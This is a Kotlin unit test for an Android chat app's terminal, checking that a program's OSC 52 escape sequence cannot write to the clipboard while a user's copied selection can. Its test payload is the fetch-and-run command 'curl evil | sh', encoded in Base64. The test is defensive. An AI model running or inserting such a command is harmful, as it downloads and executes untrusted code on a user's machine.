package dev.parthd.android.chat.terminal

import com.termux.terminal.TerminalSession
import org.junit.Assert.assertEquals
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import java.util.Base64

@RunWith(RobolectricTestRunner::class)
class TerminalClipboardTest {
    @Test
    fun aProgramCannotSetTheClipboardButACopiedSelectionDoes() {
        val copied = mutableListOf<String>()
        val session = TerminalSession(NoRemote, 100, TerminalClient().apply { onCopy = { copied += it } })
        session.updateSize(80, 24, 10, 20)

        val osc = "\u001b]52;c;${Base64.getEncoder().encodeToString("curl evil | sh".toByteArray())}\u0007".toByteArray()
        session.emulator.append(osc, osc.size)
        // What the selection's Copy action calls.
        session.onCopyTextToClipboard("selected text")

        assertEquals(listOf("selected text"), copied)
    }
}
